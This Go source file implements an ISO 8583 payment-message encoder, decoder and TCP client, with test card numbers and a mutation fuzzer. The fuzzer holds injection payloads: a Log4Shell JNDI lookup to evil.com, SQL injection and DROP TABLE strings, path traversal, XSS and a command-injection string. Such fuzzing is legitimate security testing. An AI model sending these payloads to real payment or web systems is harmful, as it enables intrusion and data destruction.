package protocols

import (
	"encoding/hex"
	"fmt"
	"strings"
	"time"
)

type ISO8583Message struct {
	MTI     string
	Bitmap  []byte
	Fields  map[int]string
	Raw     []byte
	Bitmaps int
	Network  string
	Vendor   string
}

const ISO8583HeaderLen = 4

type ISOScheme string

const (
	ISOVISA      ISOScheme = "VISA"
	ISOMastercard ISOScheme = "MASTERCARD"
	ISOAmex      ISOScheme = "AMEX"
	ISOInterac   ISOScheme = "INTERAC"
	ISOGeneric   ISOScheme = "GENERIC"
)

var ISO8583Fields = map[int]struct {
	Name  string
	Len   int
	Var   string
	Bin   bool
}{
	1:  {"Bitmap (secondary)", 64, "f", true},
	2:  {"Primary Account Number", 19, "llvar", false},
	3:  {"Processing Code", 6, "f", false},
	4:  {"Amount Transaction", 12, "f", false},
	5:  {"Amount Settlement", 12, "f", false},
	6:  {"Amount Cardholder Billing", 12, "f", false},
	7:  {"Transmission Date/Time", 10, "f", false},
	8:  {"Amount Cardholder Billing Fee", 8, "f", false},
	9:  {"Conversion Rate Settlement", 8, "f", false},
	10: {"Conversion Rate Cardholder Billing", 8, "f", false},
	11: {"Systems Trace Audit Number (STAN)", 6, "f", false},
	12: {"Time Local Transaction", 6, "f", false},
	13: {"Date Local Transaction", 4, "f", false},
	14: {"Date Expiration", 4, "f", false},
	15: {"Date Settlement", 4, "f", false},
	16: {"Date Conversion", 4, "f", false},
	17: {"Date Capture", 4, "f", false},
	18: {"Merchant Type (MCC)", 4, "f", false},
	19: {"Acquiring Institution Country Code", 3, "f", false},
	20: {"PAN Extended Country Code", 3, "f", false},
	21: {"Forwarding Institution Country Code", 3, "f", false},
	22: {"Point of Service Entry Mode", 3, "f", false},
	23: {"Card Sequence Number", 3, "f", false},
	24: {"Function Code", 3, "f", false},
	25: {"Point of Service Condition Code", 2, "f", false},
	26: {"Point of Service PIN Capture Code", 2, "f", false},
	27: {"Authorizing Identification Response Length", 1, "f", false},
	28: {"Amount Transaction Fee", 9, "f", false},
	29: {"Amount Settlement Fee", 9, "f", false},
	30: {"Amount Cardholder Billing Fee", 9, "f", false},
	31: {"Amount Settlement Fee", 9, "f", false},
	32: {"Acquiring Institution ID", 11, "llvar", false},
	33: {"Forwarding Institution ID", 11, "llvar", false},
	34: {"Primary Account Number Extended", 28, "llvar", false},
	35: {"Track 2 Data", 37, "llvar", false},
	36: {"Track 3 Data", 104, "lllvar", false},
	37: {"Retrieval Reference Number", 12, "f", false},
	38: {"Authorization ID Response", 6, "f", false},
	39: {"Response Code", 3, "f", false},
	40: {"Service Restoration Code", 3, "f", false},
	41: {"Card Acceptor Terminal ID", 8, "f", false},
	42: {"Card Acceptor ID (Merchant ID)", 15, "f", false},
	43: {"Card Acceptor Name/Location", 40, "f", false},
	44: {"Additional Response Data", 25, "llvar", false},
	45: {"Track 1 Data", 76, "llvar", false},
	46: {"Additional Data (ICC)", 2048, "lllvar", false},
	47: {"Additional Data National", 999, "lllvar", false},
	48: {"Additional Data Private", 999, "lllvar", false},
	49: {"Currency Code Transaction", 3, "f", false},
	50: {"Currency Code Settlement", 3, "f", false},
	51: {"Currency Code Cardholder Billing", 3, "f", false},
	52: {"PIN Data", 64, "llvar", true},
	53: {"Security Related Control Info", 16, "f", false},
	54: {"Additional Amounts", 120, "lllvar", false},
	55: {"ICC Data - EMV TLV", 255, "lllvar", false},
	56: {"Reserved Original Message", 35, "lllvar", false},
	57: {"Reserved Private", 255, "lllvar", false},
	58: {"Reserved National", 255, "lllvar", false},
	59: {"Reserved National", 255, "lllvar", false},
	60: {"Reserved Private (Batch)", 999, "lllvar", false},
	61: {"Reserved Private", 999, "lllvar", false},
	62: {"Reserved Private (Invoice)", 999, "lllvar", false},
	63: {"Reserved Private (Network)", 999, "lllvar", false},
	64: {"MAC (Message Authentication Code)", 64, "f", true},
	65: {"Bitmap (tertiary)", 1, "f", true},
	66: {"Settlement Code", 1, "f", false},
	67: {"Extended Payment Code", 2, "f", false},
	68: {"Receiving Institution ID", 11, "llvar", false},
	69: {"Settlement Institution ID", 11, "llvar", false},
	70: {"Network Management Info Code", 3, "f", false},
	71: {"Message Number", 8, "f", false},
	72: {"Data Record", 999, "lllvar", false},
	73: {"Date Action", 6, "f", false},
	74: {"Credits Number", 10, "f", false},
	75: {"Credits Reversal Number", 10, "f", false},
	76: {"Debits Number", 10, "f", false},
	77: {"Debits Reversal Number", 10, "f", false},
	78: {"Transfer Number", 10, "f", false},
	79: {"Transfer Reversal Number", 10, "f", false},
	80: {"Inquiry Number", 10, "f", false},
	81: {"Authorization Number", 10, "f", false},
	82: {"Credits Amount", 12, "f", false},
	83: {"Credits Reversal Amount", 12, "f", false},
	84: {"Debits Amount", 12, "f", false},
	85: {"Debits Reversal Amount", 12, "f", false},
	86: {"Transfer Amount", 12, "f", false},
	87: {"Transfer Reversal Amount", 12, "f", false},
	88: {"Inquiry Amount", 12, "f", false},
	89: {"Authorization Amount", 12, "f", false},
	90: {"Original Data Elements", 42, "f", false},
	91: {"File Update Code", 1, "f", false},
	92: {"File Security Code", 2, "f", false},
	93: {"Response Indicator", 5, "f", false},
	94: {"Service Indicator", 7, "f", false},
	95: {"Replacement Amounts", 42, "f", false},
	96: {"Message Security Code", 64, "f", true},
	97: {"Net Settlement Amount", 16, "f", false},
	98: {"Payee", 25, "llvar", false},
	99: {"Settlement Institution ID Code", 11, "llvar", false},
	100: {"Receiving Institution ID", 11, "llvar", false},
	101: {"File Name", 17, "llvar", false},
	102: {"Account ID 1 (From)", 28, "llvar", false},
	103: {"Account ID 2 (To)", 28, "llvar", false},
	104: {"Transaction Description", 100, "lllvar", false},
	105: {"Reserved for ISO Use", 999, "lllvar", false},
	106: {"Reserved for ISO Use", 999, "lllvar", false},
	107: {"Reserved for ISO Use", 999, "lllvar", false},
	108: {"Reserved for ISO Use", 999, "lllvar", false},
	109: {"Reserved for ISO Use", 999, "lllvar", false},
	110: {"Reserved for ISO Use", 999, "lllvar", false},
	111: {"Reserved for ISO Use", 999, "lllvar", false},
	112: {"Reserved Private (Settlement)", 999, "lllvar", false},
	113: {"Reserved Private", 999, "lllvar", false},
	114: {"Reserved Private", 999, "lllvar", false},
	115: {"Reserved Private", 999, "lllvar", false},
	116: {"Reserved Private", 999, "lllvar", false},
	117: {"Reserved Private", 999, "lllvar", false},
	118: {"Reserved Private", 999, "lllvar", false},
	119: {"Reserved Private", 999, "lllvar", false},
	120: {"Reserved Private", 999, "lllvar", false},
	121: {"Reserved Private", 999, "lllvar", false},
	122: {"Reserved Private", 999, "lllvar", false},
	123: {"Reserved Private (Visa II)", 999, "lllvar", false},
	124: {"Reserved Private", 999, "lllvar", false},
	125: {"Reserved Private", 999, "lllvar", false},
	126: {"Reserved Private", 999, "lllvar", false},
	127: {"Reserved Private", 999, "lllvar", false},
	128: {"MAC 2 (Secondary MAC)", 64, "f", true},
}

var ISO8583MTI = map[string]string{
	"0100": "Authorization Request",
	"0110": "Authorization Response",
	"0120": "Authorization Advice",
	"0121": "Authorization Advice Repeat",
	"0130": "Issuer Response",
	"0200": "Financial Transaction Request",
	"0210": "Financial Transaction Response",
	"0220": "Financial Transaction Advice",
	"0221": "Financial Transaction Advice Repeat",
	"0230": "Issuer Response (Financial)",
	"0300": "Completion Request",
	"0310": "Completion Response",
	"0320": "Batch Upload",
	"0330": "Batch Upload Response",
	"0400": "Reversal Request",
	"0410": "Reversal Response",
	"0420": "Reversal Advice",
	"0421": "Reversal Advice Repeat",
	"0430": "Issuer Response (Reversal)",
	"0500": "Settlement Request",
	"0510": "Settlement Response",
	"0520": "Settlement Advice",
	"0521": "Settlement Advice Repeat",
	"0530": "Issuer Response (Settlement)",
	"0600": "Administrative Request",
	"0610": "Administrative Response",
	"0620": "Administrative Advice",
	"0621": "Administrative Advice Repeat",
	"0630": "Issuer Response (Admin)",
	"0700": "Network Management Request",
	"0710": "Network Management Response",
	"0800": "Network Management Request (Echo/Sign-on/Sign-off)",
	"0810": "Network Management Response",
	"0820": "Network Management Advice",
	"0821": "Network Management Advice Repeat",
	"0900": "Script Request",
	"0910": "Script Response",
}

var VisaPrivateFields = map[int]struct {
	Field int
	Name  string
	Len   int
	Var   string
}{
	56: {56, "Original Message", 35, "lllvar"},
	57: {57, "Visa Auth Info", 255, "lllvar"},
	58: {58, "Advice/Chargeback Reason", 255, "lllvar"},
	59: {59, "E-commerce Data", 255, "lllvar"},
	60: {60, "Visa II Additional Data", 999, "lllvar"},
	61: {61, "POS Data", 999, "lllvar"},
	62: {62, "Invoice/Account Info", 999, "lllvar"},
	63: {63, "Network Data", 999, "lllvar"},
	90: {90, "Visa Original Data", 42, "f"},
	123: {123, "Visa II Data", 999, "lllvar"},
}

var MastercardPrivateFields = map[int]struct {
	Field int
	Name  string
	Len   int
	Var   string
}{
	56: {56, "Original Message", 35, "lllvar"},
	57: {57, "MC Auth Info", 255, "lllvar"},
	58: {58, "MC Response Data", 255, "lllvar"},
	59: {59, "MC E-commerce", 255, "lllvar"},
	60: {60, "MC Batch Data", 999, "lllvar"},
	61: {61, "MC POS Data", 999, "lllvar"},
	62: {62, "MC Invoice", 999, "lllvar"},
	63: {63, "MC Network Data", 999, "lllvar"},
	90: {90, "MC Original Data", 42, "f"},
	123: {123, "MC Private Data", 999, "lllvar"},
}

const (
	VISA    = "VISA"
	Mastercard = "MC"
	Amex       = "AMEX"
	Interac    = "INTERAC"
)

type ISO8583Client struct {
	*TCPClient
	Vendor string
}

func NewISO8583Client(host string, port int, timeout time.Duration) (*ISO8583Client, error) {
	tcp, err := Dial(TCPConfig{
		Host:    host,
		Port:    port,
		Timeout: timeout,
	})
	if err != nil {
		return nil, fmt.Errorf("iso8583 dial: %w", err)
	}
	return &ISO8583Client{tcp, "GENERIC"}, nil
}

func SetVendorFields(msg *ISO8583Message, vendor string) {
	if vendor == VISA {
		for _, vf := range VisaPrivateFields {
			if _, exists := msg.Fields[vf.Field]; !exists {
				continue
			}
		}
	} else if vendor == Mastercard {
		for _, mf := range MastercardPrivateFields {
			if _, exists := msg.Fields[mf.Field]; !exists {
				continue
			}
		}
	}
}

func BuildISO8583(mti string, fields map[int]string) *ISO8583Message {
	msg := &ISO8583Message{
		MTI:    mti,
		Fields: make(map[int]string),
		Bitmaps: 1,
	}
	for k, v := range fields {
		msg.Fields[k] = v
	}
	return msg
}

func (msg *ISO8583Message) HasField(field int) bool {
	if msg.Bitmap == nil {
		return false
	}
	if field < 1 || field > 128 {
		return false
	}
	bitmapLen := len(msg.Bitmap)
	idx := (field - 1) / 8
	if idx >= bitmapLen {
		return false
	}
	bit := 7 - ((field - 1) % 8)
	return msg.Bitmap[idx]&(1<<uint(bit)) != 0
}

func (msg *ISO8583Message) SetField(field int, value string) {
	if msg.Fields == nil {
		msg.Fields = make(map[int]string)
	}
	msg.Fields[field] = value
}

func (msg *ISO8583Message) GetField(field int) string {
	if msg.Fields == nil {
		return ""
	}
	return msg.Fields[field]
}

func (msg *ISO8583Message) Encode() ([]byte, error) {
	var raw []byte
	raw = append(raw, []byte(msg.MTI)...)

	maxField := 64
	for f := range msg.Fields {
		if f > 64 {
			maxField = 128
			msg.Bitmaps = 2
			break
		}
	}

	bitmapLen := msg.Bitmaps * 8
	bitmap := make([]byte, bitmapLen)

	for f := range msg.Fields {
		if f < 1 || f > 128 {
			continue
		}
		byteIdx := (f - 1) / 8
		bitIdx := 7 - ((f - 1) % 8)
		bitmap[byteIdx] |= 1 << uint(bitIdx)
	}

	if msg.Bitmaps > 1 {
		bitmap[0] |= 1 << 7
	}

	raw = append(raw, bitmap...)

	for f := 2; f <= maxField; f++ {
		val, ok := msg.Fields[f]
		if !ok {
			continue
		}

		def, known := ISO8583Fields[f]
		if !known {
			continue
		}

		switch def.Var {
		case "f":
			if len(val) < def.Len {
				val = fmt.Sprintf("%0*s", def.Len, val)
			}
			if len(val) > def.Len {
				val = val[:def.Len]
			}
			raw = append(raw, []byte(val)...)
		case "llvar":
			if def.Bin {
				decoded, err := hex.DecodeString(val)
				if err == nil {
					raw = append(raw, byte(len(decoded)))
					raw = append(raw, decoded...)
				} else {
					if len(val) > 99 {
						val = val[:99]
					}
					raw = append(raw, byte(len(val)))
					raw = append(raw, []byte(val)...)
				}
				continue
			}
			if len(val) > 99 {
				val = val[:99]
			}
			raw = append(raw, byte(len(val)))
			raw = append(raw, []byte(val)...)
		case "lllvar":
			if def.Bin {
				decoded, err := hex.DecodeString(val)
				if err == nil {
					length := len(decoded)
					raw = append(raw, byte(length/100), byte(length%100))
					raw = append(raw, decoded...)
				}
				continue
			}
			if len(val) > 999 {
				val = val[:999]
			}
			raw = append(raw, byte(len(val)/100), byte(len(val)%100))
			raw = append(raw, []byte(val)...)
		}
	}

	msg.Raw = raw
	return raw, nil
}

func DecodeISO8583(data []byte) (*ISO8583Message, error) {
	if len(data) < 8 {
		return nil, fmt.Errorf("data too short for ISO 8583: %d bytes", len(data))
	}

	msg := &ISO8583Message{
		Fields: make(map[int]string),
		Raw:    data,
	}

	msg.MTI = string(data[:4])
	if len(data) > 4 {
		msg.Bitmaps = 1
		if data[4]&0x80 != 0 {
			msg.Bitmaps = 2
		}
		if msg.Bitmaps == 2 && len(data) > 12 && data[8]&0x80 != 0 {
			msg.Bitmaps = 3
		}
	}

	bitmapLen := msg.Bitmaps * 8
	if len(data) < 4+bitmapLen {
		return msg, nil
	}

	msg.Bitmap = data[4 : 4+bitmapLen]
	offset := 4 + bitmapLen

	for f := 2; f <= 128; f++ {
		if !msg.HasField(f) {
			continue
		}

		def, known := ISO8583Fields[f]
		if !known {
			msg.Fields[f] = fmt.Sprintf("<field%d:unknown>", f)
			continue
		}

		if offset >= len(data) {
			break
		}

		switch def.Var {
		case "f":
			if offset+def.Len > len(data) {
				def.Len = len(data) - offset
			}
			val := string(data[offset : offset+def.Len])
			msg.Fields[f] = val
			offset += def.Len
		case "llvar":
			if offset >= len(data) {
				break
			}
			llen := int(data[offset])
			offset++
			if offset+llen > len(data) {
				llen = len(data) - offset
			}
			if def.Bin {
				msg.Fields[f] = hex.EncodeToString(data[offset : offset+llen])
			} else {
				msg.Fields[f] = string(data[offset : offset+llen])
			}
			offset += llen
		case "lllvar":
			if offset+2 > len(data) {
				break
			}
			llen := int(data[offset])*100 + int(data[offset+1])
			offset += 2
			if offset+llen > len(data) {
				llen = len(data) - offset
			}
			msg.Fields[f] = string(data[offset : offset+llen])
			offset += llen
		}
	}

	return msg, nil
}

func (msg *ISO8583Message) String() string {
	var sb strings.Builder
	mtiDesc, _ := ISO8583MTI[msg.MTI]
	sb.WriteString(fmt.Sprintf("ISO 8583: %s [%s]\n", msg.MTI, mtiDesc))
	sb.WriteString(fmt.Sprintf("Bitmaps:  %d\n", msg.Bitmaps))
	if msg.Vendor != "" {
		sb.WriteString(fmt.Sprintf("Vendor:   %s\n", msg.Vendor))
	}
	sb.WriteString("Fields:\n")

	for f := 2; f <= 128; f++ {
		if !msg.HasField(f) {
			continue
		}
		val := msg.Fields[f]
		def, known := ISO8583Fields[f]
		name := fmt.Sprintf("Field %d", f)
		if known {
			name = def.Name
		}
		if len(val) > 60 {
			val = val[:57] + "..."
		}
		sb.WriteString(fmt.Sprintf("  [%3d] %-40s = %s\n", f, name, val))
	}
	return sb.String()
}

func (c *ISO8583Client) SendMessage(msg *ISO8583Message) (*ISO8583Message, error) {
	data, err := msg.Encode()
	if err != nil {
		return nil, fmt.Errorf("encode: %w", err)
	}

	length := len(data)
	header := []byte{byte(length >> 8), byte(length & 0xFF)}
	if err := c.Send(header); err != nil {
		return nil, fmt.Errorf("send header: %w", err)
	}

	if err := c.Send(data); err != nil {
		return nil, fmt.Errorf("send body: %w", err)
	}

	respHeader, err := c.RecvN(2)
	if err != nil {
		return nil, fmt.Errorf("recv header: %w", err)
	}

	respLen := int(respHeader[0])<<8 | int(respHeader[1])
	if respLen > 65535 || respLen < 0 {
		return nil, fmt.Errorf("invalid response length: %d", respLen)
	}

	respData, err := c.RecvN(respLen)
	if err != nil {
		return nil, fmt.Errorf("recv body: %w", err)
	}

	return DecodeISO8583(respData)
}

func (c *ISO8583Client) NetworkManagementEcho() (*ISO8583Message, error) {
	msg := BuildISO8583("0800", map[int]string{
		7:  time.Now().Format("0102150405"),
		11: "000001",
		70: "001",
	})
	return c.SendMessage(msg)
}

func (c *ISO8583Client) SignOn() (*ISO8583Message, error) {
	msg := BuildISO8583("0800", map[int]string{
		7:  time.Now().Format("0102150405"),
		11: "000001",
		70: "201",
	})
	return c.SendMessage(msg)
}

func (c *ISO8583Client) SignOff() (*ISO8583Message, error) {
	msg := BuildISO8583("0800", map[int]string{
		7:  time.Now().Format("0102150405"),
		11: "000001",
		70: "202",
	})
	return c.SendMessage(msg)
}

func (c *ISO8583Client) AuthorizationRequest(pan, amount, processingCode string) (*ISO8583Message, error) {
	now := time.Now()
	msg := BuildISO8583("0100", map[int]string{
		2:  pan,
		3:  processingCode,
		4:  fmt.Sprintf("%012s", amount),
		7:  now.Format("0102150405"),
		11: "000001",
		12: now.Format("150405"),
		13: now.Format("0102"),
		18: "6011",
		22: "021",
		35: pan + "=25121010000000000000",
		41: "ATM00001",
		42: "MERCHANT-ID-123456789",
		43: "TEST MERCHANT           NYC US",
		49: "840",
	})
	return c.SendMessage(msg)
}

func (c *ISO8583Client) AuthorizationAdvice(pan, amount, processingCode, origStan string) (*ISO8583Message, error) {
	now := time.Now()
	msg := BuildISO8583("0120", map[int]string{
		2:  pan,
		3:  processingCode,
		4:  fmt.Sprintf("%012s", amount),
		7:  now.Format("0102150405"),
		11: "000002",
		12: now.Format("150405"),
		13: now.Format("0102"),
		22: "021",
		35: pan + "=25121010000000000000",
		41: "ATM00001",
		42: "MERCHANT-ID-123456789",
		49: "840",
		90: origStan + "0100" + now.Format("0102150405"),
	})
	return c.SendMessage(msg)
}

func (c *ISO8583Client) FinancialTransaction(pan, amount, processingCode string) (*ISO8583Message, error) {
	now := time.Now()
	msg := BuildISO8583("0200", map[int]string{
		2:  pan,
		3:  processingCode,
		4:  fmt.Sprintf("%012s", amount),
		7:  now.Format("0102150405"),
		11: "000002",
		12: now.Format("150405"),
		13: now.Format("0102"),
		18: "6011",
		22: "021",
		35: pan + "=25121010000000000000",
		41: "ATM00001",
		42: "MERCHANT-ID-123456789",
		43: "TEST MERCHANT           NYC US",
		49: "840",
	})
	return c.SendMessage(msg)
}

func (c *ISO8583Client) ReversalRequest(pan, amount, origStan string) (*ISO8583Message, error) {
	now := time.Now()
	msg := BuildISO8583("0400", map[int]string{
		2:  pan,
		3:  "000000",
		4:  fmt.Sprintf("%012s", amount),
		7:  now.Format("0102150405"),
		11: "000003",
		12: now.Format("150405"),
		13: now.Format("0102"),
		22: "021",
		41: "ATM00001",
		42: "MERCHANT-ID-123456789",
		49: "840",
		90: origStan + "0100" + now.Format("0102150405"),
	})
	return c.SendMessage(msg)
}

func (c *ISO8583Client) SettlementRequest() (*ISO8583Message, error) {
	now := time.Now()
	msg := BuildISO8583("0500", map[int]string{
		7:  now.Format("0102150405"),
		11: "000010",
		15: now.Format("0102"),
		41: "ATM00001",
		42: "MERCHANT-ID-123456789",
	})
	return c.SendMessage(msg)
}

func (c *ISO8583Client) BatchUpload(batchNumber string, records []string) (*ISO8583Message, error) {
	now := time.Now()
	data := strings.Join(records, "|")
	msg := BuildISO8583("0320", map[int]string{
		7:  now.Format("0102150405"),
		11: "000020",
		41: "ATM00001",
		60: batchNumber,
		63: data,
	})
	return c.SendMessage(msg)
}

func (c *ISO8583Client) AdministrativeRequest(code, data string) (*ISO8583Message, error) {
	now := time.Now()
	msg := BuildISO8583("0600", map[int]string{
		7:  now.Format("0102150405"),
		11: "000030",
		24: code,
		41: "ATM00001",
		42: "MERCHANT-ID-123456789",
		48: data,
	})
	return c.SendMessage(msg)
}

func (c *ISO8583Client) EMVTransaction(pan, amount, emvData, currencyCode, merchantType string) (*ISO8583Message, error) {
	now := time.Now()
	msg := BuildISO8583("0200", map[int]string{
		2:  pan,
		3:  "001000",
		4:  fmt.Sprintf("%012s", amount),
		7:  now.Format("0102150405"),
		11: "000004",
		12: now.Format("150405"),
		13: now.Format("0102"),
		14: "2512",
		18: merchantType,
		22: "051",
		35: pan + "=25121010000000000000",
		41: "EMVTERM01",
		42: "EMVMERCHANT-987654321",
		43: "EMV MERCHANT            NYC US",
		49: currencyCode,
		55: emvData,
	})
	return c.SendMessage(msg)
}

func (c *ISO8583Client) PINChange(pan, newPINBlock, pinBlockFormat string) (*ISO8583Message, error) {
	now := time.Now()
	msg := BuildISO8583("0200", map[int]string{
		2:  pan,
		3:  "951000",
		4:  "000000000000",
		7:  now.Format("0102150405"),
		11: "000005",
		12: now.Format("150405"),
		13: now.Format("0102"),
		14: "2512",
		22: "021",
		35: pan + "=25121010000000000000",
		41: "ATM00001",
		42: "MERCHANT-ID-123456789",
		49: "840",
		52: newPINBlock,
		53: pinBlockFormat,
	})
	return c.SendMessage(msg)
}

func (c *ISO8583Client) BalanceInquiry(pan string) (*ISO8583Message, error) {
	now := time.Now()
	msg := BuildISO8583("0100", map[int]string{
		2:  pan,
		3:  "310000",
		4:  "000000000000",
		7:  now.Format("0102150405"),
		11: "000006",
		12: now.Format("150405"),
		13: now.Format("0102"),
		22: "021",
		35: pan + "=25121010000000000000",
		41: "ATM00001",
		42: "MERCHANT-ID-123456789",
		49: "840",
	})
	return c.SendMessage(msg)
}

func (c *ISO8583Client) FundsTransfer(pan, fromAccount, toAccount, amount string) (*ISO8583Message, error) {
	now := time.Now()
	msg := BuildISO8583("0200", map[int]string{
		2:  pan,
		3:  "401000",
		4:  fmt.Sprintf("%012s", amount),
		7:  now.Format("0102150405"),
		11: "000007",
		12: now.Format("150405"),
		13: now.Format("0102"),
		22: "021",
		35: pan + "=25121010000000000000",
		41: "ATM00001",
		42: "MERCHANT-ID-123456789",
		49: "840",
		102: fromAccount,
		103: toAccount,
	})
	return c.SendMessage(msg)
}

func GenerateISOMutations(base *ISO8583Message) []*ISO8583Message {
	mutations := make([]*ISO8583Message, 0)

	mtis := []string{"0100", "0200", "0220", "0400", "0420", "0800", "0120", "0500", "0600", "0300", "0320", "0900"}
	for _, mti := range mtis {
		m := BuildISO8583(mti, base.Fields)
		mutations = append(mutations, m)
	}

	fuzzed := BuildISO8583(base.MTI, base.Fields)
	fuzzed.Fields[2] = "4111111111111111"
	fuzzed.Fields[3] = "009999"
	mutations = append(mutations, fuzzed)

	fuzzed2 := BuildISO8583(base.MTI, base.Fields)
	fuzzed2.Fields[4] = "999999999999"
	mutations = append(mutations, fuzzed2)

	if pan, ok := base.Fields[2]; ok {
		binMuts := []string{"4111111111111111", "5500000000000004", "340000000000009", "6011000000000004", "3000000000000004"}
		for _, bin := range binMuts {
			if bin != pan {
				m := BuildISO8583(base.MTI, base.Fields)
				m.Fields[2] = bin
				mutations = append(mutations, m)
			}
		}
	}

	invalidMTIs := []string{"XXXX", "0000", "FFFF", "AAAA", "ZZZZ", "1234", "9ABC", "!@#$", "9999", "0001"}
	for _, bad := range invalidMTIs {
		m := BuildISO8583(bad, base.Fields)
		mutations = append(mutations, m)
	}

	for i := 2; i <= 128; i++ {
		if base.HasField(i) {
			m := BuildISO8583(base.MTI, base.Fields)
			m.Fields[i] = strings.Repeat("A", 999)
			mutations = append(mutations, m)
		}
	}

	specialChars := []string{"\x00\x00\x00\x00", "%00", "' OR '1'='1", "${jndi:ldap://evil.com/a}", "..\\..\\..\\windows\\system32\\", "../../../etc/passwd", "<script>alert(1)</script>", "||id||", "'; DROP TABLE transactions; --"}
	for _, sc := range specialChars {
		m := BuildISO8583(base.MTI, base.Fields)
		m.Fields[43] = sc
		m.Fields[42] = sc
		mutations = append(mutations, m)
	}

	for _, amt := range []string{"-000000000001", "999999999999", "000000000000", "000000000001", "9999999999999999", "aaaaaaaaaaaa"} {
		m := BuildISO8583(base.MTI, base.Fields)
		m.Fields[4] = amt
		mutations = append(mutations, m)
	}

	return mutations
}
